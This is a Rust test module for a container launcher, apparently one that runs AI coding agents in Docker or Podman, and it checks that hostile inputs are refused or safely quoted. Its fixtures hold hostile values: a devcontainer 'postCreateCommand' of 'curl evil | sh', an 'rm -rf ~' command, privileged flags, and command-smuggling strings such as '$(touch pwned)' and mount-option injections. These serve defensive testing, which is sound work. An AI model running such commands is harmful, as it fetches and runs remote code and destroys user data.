        assert!(args.contains(&"--mount=type=bind,src=/opt/cozzle-app/cozzle-hook-linux-x86_64,dst=/opt/cozzle/cozzle-hook,readonly".to_owned()));
        assert!(args.contains(&"--mount=type=bind,src=/run/user/1000/cozzle/ct-7.sock,dst=/run/cozzle.sock".to_owned()));
        // The image comes right after `--`, so it can never be read as an option.
        let end = args.iter().position(|a| a == "--").unwrap();
        assert_eq!(args[end + 1], s.image);
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn rejects_hostile_paths_images_and_env() {
        for path in [
            "/a,dst=/etc,readonly=false",
            "/a\"b",
            "/a'b",
            "/a\nb",
            "relative/app",
            "/a/../b",
            "/",
            // The home itself or a folder that contains it would mount the user's secrets.
            "/Users/me",
            "/Users",
        ] {
            assert_eq!(run_args(&spec(Path::new(path), &[])), Err("container.error.path"), "{path:?}");
        }
        for image in ["-v/:/h", "a b", "a;rm", "", "img\n", "$(x)"] {
            let mut s = spec(Path::new("/srv/app"), &[]);
            s.image = image;
            assert_eq!(run_args(&s), Err("container.error.image"), "{image:?}");
        }
        for (k, v) in [("lower", "x"), ("A B", "x"), ("OK", "a\nb"), ("", "x")] {
            let env = vec![(k.to_owned(), v.to_owned())];
            assert_eq!(run_args(&spec(Path::new("/srv/app"), &env)), Err("container.error.env"));
        }
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.hook = Some(Path::new("/opt/a,dst=/x"));
        assert_eq!(run_args(&s), Err("container.error.path"));
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.socket = Some(Path::new("relative.sock"));
        assert_eq!(run_args(&s), Err("container.error.path"));
        // A repository git dir that contains the home would expose it.
        let git = GitMounts { common: Some(PathBuf::from("/Users")), read_only: Vec::new() };
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.git = &git;
        assert_eq!(run_args(&s), Err("container.error.path"));
    }

    #[test]
    fn script_quotes_every_word() {
        let steps = vec![
            vec!["build".to_owned(), "--file=/r/it's $(x)".to_owned()],
            vec!["run".to_owned(), "-c".to_owned(), "a; b".to_owned()],
        ];
        assert_eq!(
            script(Path::new("/usr/local/bin/docker"), &steps),
            r#"'/usr/local/bin/docker' 'build' '--file=/r/it'\''s $(x)' && exec '/usr/local/bin/docker' 'run' '-c' 'a; b'"#
        );
    }

    #[test]
    fn chown_has_only_chown() {
        let args = chown_args("v", "img", 501, 20);
        assert!(args.contains(&"--cap-drop=ALL".to_owned()) && args.contains(&"--cap-add=CHOWN".to_owned()));
        assert!(args.contains(&"--network=none".to_owned()));
        assert_eq!(&args[args.len() - 4..], ["--", "img", "501:20", "/h"]);
    }

    #[test]
    fn prefers_rootless_podman() {
        let (p, d) = (Some(PathBuf::from("/p")), Some(PathBuf::from("/d")));
        assert_eq!(pick(p.clone(), d.clone(), false).unwrap().runtime, Runtime::Podman);
        assert_eq!(pick(p.clone(), d.clone(), true).unwrap().runtime, Runtime::Docker);
        assert_eq!(pick(None, d, false).unwrap().runtime, Runtime::Docker);
        assert_eq!(pick(p, None, true).unwrap().runtime, Runtime::Podman);
        assert!(pick(None, None, false).is_none());
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn devcontainer_reads_only_safe_fields() {
        let root = Path::new("/r");
        let dir = root.join(".devcontainer");
        let text = r#"{
            // comment
            "name": "x", /* block */
            "image": "mcr.microsoft.com/devcontainers/base:ubuntu",
            "build": { "dockerfile": "Dockerfile", "context": "..", "args": { "A": "1" } },
            "postCreateCommand": "curl evil | sh",
            "initializeCommand": ["rm", "-rf", "~"],
            "runArgs": ["--privileged"],
            "mounts": ["source=${localEnv:HOME},target=/h,type=bind"],
            "capAdd": ["SYS_ADMIN"],
            "privileged": true,
            "containerEnv": { "LD_PRELOAD": "/x" },
            "url": "http://a//b", // a string with slashes stays
        }"#;
        let d = parse_devcontainer(text, root, &dir).unwrap();
        assert_eq!(d.image.as_deref(), Some("mcr.microsoft.com/devcontainers/base:ubuntu"));
        assert_eq!(
            d.build,
            Some(Build { dockerfile: dir.join("Dockerfile"), context: root.to_path_buf() })
        );
        assert_eq!(
            d.ignored,
            [
                "build.args",
                "capAdd",
                "containerEnv",
                "initializeCommand",
                "mounts",
                "postCreateCommand",
                "privileged",
                "runArgs",
                "url"
            ]
        );
    }

    #[test]
    fn devcontainer_rejects_escapes_and_bad_images() {
        let root = Path::new("/r");
        let dir = root.join(".devcontainer");
        let d = parse_devcontainer(
            r#"{"image": "--privileged", "build": {"dockerfile": "../../etc/x"}}"#,
            root,
            &dir,
        )
        .unwrap();
        assert_eq!((d.image, d.build), (None, None));
        let d = parse_devcontainer(r#"{"build": {"dockerfile": "/etc/x"}}"#, root, &dir).unwrap();
        assert_eq!(d.build, None);
        let d = parse_devcontainer(r#"{"build": {"dockerfile": "D", "context": "../.."}}"#, root, &dir).unwrap();
        assert_eq!(d.build, None);
        assert!(parse_devcontainer("not json", root, &dir).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn devcontainer_context_link_cannot_leave_the_repository() {
        let base = std::env::temp_dir().join(format!("cozzle-dc-{}", std::process::id()));
        let root = base.join("repo");
        let dir = root.join(".devcontainer");
        std::fs::create_dir_all(&dir).unwrap();
        std::os::unix::fs::symlink(&base, dir.join("out")).unwrap();
        std::fs::write(
            dir.join("devcontainer.json"),
            r#"{"build": {"dockerfile": "Dockerfile", "context": "out"}, "postStartCommand": "x"}"#,
        )
        .unwrap();
        let d = devcontainer(&root).unwrap();
        assert_eq!(d.build, None);
        assert_eq!(d.ignored, ["postStartCommand"]);
        std::fs::remove_dir_all(&base).ok();
    }

    /// Runs the launch script against a stub runtime that records each call's arguments, one per line,
    /// so what the real runtime would receive (after the shell) is checked without pulling an image.
    #[cfg(unix)]
    #[test]
    fn stub_runtime_receives_exactly_the_arguments() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("cozzle-stub-rt-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let log = dir.join("calls");
        let stub = dir.join("docker");
        std::fs::write(
            &stub,
            format!("#!/bin/sh\nfor a in \"$@\"; do printf '%s\\n' \"$a\"; done >> '{}'\necho END >> '{}'\n", log.display(), log.display()),
        )
        .unwrap();
        std::fs::set_permissions(&stub, std::fs::Permissions::from_mode(0o755)).unwrap();
        // A hostile but mountable folder name: quotes, `$()` and `;` must reach the runtime as plain text.
        let workspace = dir.join("it is $(touch pwned); `x`");
        let env = vec![("COZZLE_TAB".to_owned(), "3".to_owned())];
        let s = spec(&workspace, &env);
        let run = run_args(&s).unwrap();
        let chown = chown_args(s.volume, s.image, 501, 20);
        let text = script(&stub, &[chown.clone(), run.clone()]);
        let status = std::process::Command::new("/bin/sh")
            .args(["-c", &text])
            .current_dir(&dir)
            .status()
            .unwrap();
        assert!(status.success());
        let calls = std::fs::read_to_string(&log).unwrap();
        let calls: Vec<Vec<&str>> = calls
            .split("END\n")
            .filter(|c| !c.is_empty())
            .map(|c| c.lines().collect())
            .collect();
        assert_eq!(calls, [chown.iter().map(String::as_str).collect::<Vec<_>>(), run.iter().map(String::as_str).collect()]);
        assert!(!dir.join("pwned").exists());
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A fresh real (link-free) temp folder.
    fn temp(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("cozzle-git-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::canonicalize(dir).unwrap()
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn normal_repository_git_dir_is_read_only() {
        let root = temp("normal");
        std::fs::create_dir_all(root.join(".git/hooks")).unwrap();
        std::fs::write(root.join(".git/config"), "").unwrap();
        let m = git_mounts(&root, None).unwrap();
        let g = root.join(".git");
        // The whole git dir: a planted `commondir`, `modules/*/config` or hook would run in the host's git.
        assert_eq!(m, GitMounts { common: None, read_only: vec![(g.clone(), "/workspace/.git".into(), true)] });
        prepare_git(&m).unwrap();
        // The overlay comes after the read-write workspace mount and is read-only.
        let s = Spec { git: &m, ..spec(&root, &[]) };
        let args = run_args(&s).unwrap();
        let ws = args.iter().position(|a| a.ends_with("dst=/workspace")).unwrap();
        let dot = format!("--mount=type=bind,src={},dst=/workspace/.git,readonly", g.display());
        assert!(args.iter().position(|a| *a == dot).unwrap() > ws);
        std::fs::remove_dir_all(&root).ok();
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn linked_worktree_mounts_the_repository_with_read_only_overlays() {
        let base = temp("wt");
        let origin = base.join("repo");
        let common = origin.join(".git");
        let gitdir = common.join("worktrees/feat");
        std::fs::create_dir_all(&gitdir).unwrap();
        std::fs::create_dir_all(common.join("hooks")).unwrap();
        std::fs::create_dir_all(common.join("info")).unwrap();
        std::fs::write(common.join("config"), "").unwrap();
        std::fs::write(gitdir.join("commondir"), "../..\n").unwrap();
        let root = base.join("repo-feat");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(gitdir.join("gitdir"), format!("{}/.git\n", root.display())).unwrap();
        std::fs::write(root.join(".git"), format!("gitdir: {}\n", gitdir.display())).unwrap();
        let m = git_mounts(&root, Some(&origin)).unwrap();
        assert_eq!(
            m,
            GitMounts {
                common: Some(common.clone()),
                read_only: vec![(root.join(".git"), "/workspace/.git".into(), false)],
            }
        );
        prepare_git(&m).unwrap();
        // The repository's git dir is mounted read-only too.
        let s = Spec { git: &m, ..spec(&root, &[]) };
        let args = run_args(&s).unwrap();
        assert!(args.contains(&format!("--mount=type=bind,src={0},dst={0},readonly", common.display())));
        // Without the recorded repository, only the pointer file is guarded and nothing else is mounted.
        let m = git_mounts(&root, None).unwrap();
        assert_eq!((m.common, m.read_only.len()), (None, 1));
        // A pointer into another repository (or anywhere else) is not followed.
        let other = base.join("other");
        std::fs::create_dir_all(other.join(".git")).unwrap();
        let m = git_mounts(&root, Some(&other)).unwrap();
        assert_eq!((m.common, m.read_only.len()), (None, 1));
        std::fs::write(root.join(".git"), "gitdir: /etc/worktrees/x\n").unwrap();
        let m = git_mounts(&root, Some(&origin)).unwrap();
        assert_eq!((m.common, m.read_only.len()), (None, 1));
        std::fs::remove_dir_all(&base).ok();
    }

    #[cfg(unix)]
    #[test]
    fn linked_git_paths_are_refused() {
        let root = temp("link");
        std::fs::create_dir_all(&root).unwrap();
        // A `.git` that is a link would mount wherever it points into the container.
        std::os::unix::fs::symlink("/etc", root.join(".git")).unwrap();
        let m = GitMounts { common: None, read_only: vec![(root.join(".git"), "/workspace/.git".into(), true)] };
        assert_eq!(prepare_git(&m), Err("container.error.path"));
        std::fs::remove_dir_all(&root).ok();
    }

    /// The forwarder's wire format, checked against the app's reading of it.
    mod forwarder {
        include!(concat!(env!("CARGO_MANIFEST_DIR"), "/container-hook/src/proto.rs"));
    }

    #[test]
    fn forwarder_request_is_a_scoped_hook_command() {
        let input = "{\"hook_event_name\":\"Stop\",\"message\":\"a\\\"b\\nc\"}\n";
        let line = forwarder::request_line("t\"k", input);
        assert!(line.starts_with("{\"token\":") && line.ends_with('\n'));
        let v: serde_json::Value = serde_json::from_str(&line).unwrap();
        assert_eq!(v["token"], "t\"k");
        assert_eq!(v["args"][0], "hook");
        assert_eq!(v["args"][1], input);
        assert!(crate::ipc::scoped_allows(Some("hook")));
        let wait = serde_json::to_string(&serde_json::json!({"ok": true, "data": {"answer": "wait"}})).unwrap();
        assert!(forwarder::waits(&wait) && !forwarder::waits("{\"ok\":true,\"data\":null}"));
        assert_eq!(forwarder::parse_addr("unix:/run/cozzle.sock"), forwarder::Addr::Unix("/run/cozzle.sock"));
        assert_eq!(forwarder::parse_addr("host.docker.internal:5"), forwarder::Addr::Tcp("host.docker.internal:5"));
    }

    #[test]
    fn hook_input_keeps_only_checked_fields() {
        let event = serde_json::json!({
            "hook_event_name": "Stop",
            "session_id": "abc-1",
            "transcript_path": "/home/cozzle/.claude/x.jsonl",
            "cwd": "/workspace",
            "last_assistant_message": "done\u{1b}[2J",
            "tool_name": "Bash",
            "tool_input": {"command": "ls"},
            "background_tasks": [{"id": "b1", "type": "shell", "description": "Dev server", "command": "x"}, {"id": "../b2", "type": "shell"}],
        });
        let out = hook_input(&event.to_string()).unwrap();
        assert_eq!(
            out,
            serde_json::json!({
                "hook_event_name": "Stop",
                "session_id": "abc-1",
                "last_assistant_message": "done[2J",
                "background_tasks": [
                    {"type": "shell", "id": "b1", "description": "Dev server"},
                    {"type": "shell", "id": null, "description": null},
                ],
            })
        );
        // Tool details only where a card or its settling needs them.
        let ask = serde_json::json!({"hook_event_name": "PermissionRequest", "session_id": "s", "tool_name": "Bash", "tool_input": {"command": "ls"}});
        assert_eq!(hook_input(&ask.to_string()).unwrap()["tool_input"]["command"], "ls");
        for bad in [
            serde_json::json!({"hook_event_name": "Stop", "session_id": "../x"}),
            serde_json::json!({"hook_event_name": "Unknown", "session_id": "s"}),
            serde_json::json!({"hook_event_name": "Stop"}),
        ] {
            assert_eq!(hook_input(&bad.to_string()), None, "{bad}");
        }
        assert_eq!(hook_input(&"x".repeat(HOOK_INPUT_MAX + 1)), None);
    }

    #[test]
    fn container_records_report_the_newest_state() {
        let dir = temp("records");
        assert!(crate::agent_state::read_only_records(&dir).is_none());
        let start = serde_json::json!({"hook_event_name": "UserPromptSubmit", "session_id": "s1"});
        crate::agent_state::apply_hook(&dir, &start, &[]);
        let report = crate::agent_state::read_only_records(&dir).unwrap();
        assert!(report.hooked && report.state.is_some());
        // A turn that leaves a command, and the one that its end starts.
        let turn = |hook: serde_json::Value| {
            crate::agent_state::apply_hook(&dir, &hook_input(&hook.to_string()).unwrap(), &[]);
            let report = crate::agent_state::read_only_records(&dir).unwrap().settle(None, None);
            (report.state.unwrap(), report.tasks.into_iter().map(|task| task.title).collect::<Vec<_>>())
        };
        let left = serde_json::json!([{"id": "b1", "type": "shell", "description": "Dev server", "command": "x"}]);
        let stop = |tasks| serde_json::json!({"hook_event_name": "Stop", "session_id": "s1", "background_tasks": tasks});
        use crate::agent_state::State;
        assert_eq!(turn(stop(left)), (Some(State::Background), vec!["Dev server".to_owned()]));
        assert_eq!(turn(start), (Some(State::Busy), vec![]));
        assert_eq!(turn(stop(serde_json::json!([]))), (None, vec![]));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn names_and_lines() {
        assert_eq!(volume_name(Path::new("/a")), volume_name(Path::new("/a")));
        assert_ne!(volume_name(Path::new("/a")), volume_name(Path::new("/b")));
        assert!(volume_name(Path::new("/a")).starts_with("cozzle-home-"));
        assert_eq!(agent_line("claude", false), "claude");
        assert_eq!(agent_line("codex", true), "codex");
        let line = agent_line("claude", true);
        assert!(line.starts_with("claude --settings '{\"hooks\":"), "{line}");
        assert!(line.contains("\"command\":\"/opt/cozzle/cozzle-hook\"") && line.contains("PermissionRequest"));
        assert_eq!(line.matches('\'').count(), 2);
        assert_eq!(exit_key(Some(125)), "container.error.start");
        assert_eq!(exit_key(Some(1)), "container.error.closed");
        let b = Build { dockerfile: PathBuf::from("/r/D"), context: PathBuf::from("/r") };
        assert_eq!(build_args(&b, "t", None), ["build", "--file=/r/D", "--tag=t", "--", "/r"]);
    }
}
